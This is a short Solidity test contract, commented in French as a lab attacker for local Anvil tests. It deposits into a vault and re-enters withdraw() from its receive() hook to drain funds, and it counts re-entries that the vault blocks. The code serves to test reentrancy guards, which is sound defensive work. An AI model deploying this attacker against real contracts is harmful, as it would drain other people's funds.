// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IVaultLike {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice Attaquant de laboratoire. Anvil / tests locaux uniquement.
contract ReentrancyAttacker {
    IVaultLike public immutable vault;
    uint256 public stake;
    uint256 public blockedReentries;

    constructor(IVaultLike _vault) {
        vault = _vault;
    }

    function attack() external payable {
        require(msg.value > 0, "mise nulle");
        stake = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= stake) {
            (bool ok,) = address(vault).call(abi.encodeCall(IVaultLike.withdraw, ()));
            if (!ok) blockedReentries++;
        }
    }
}
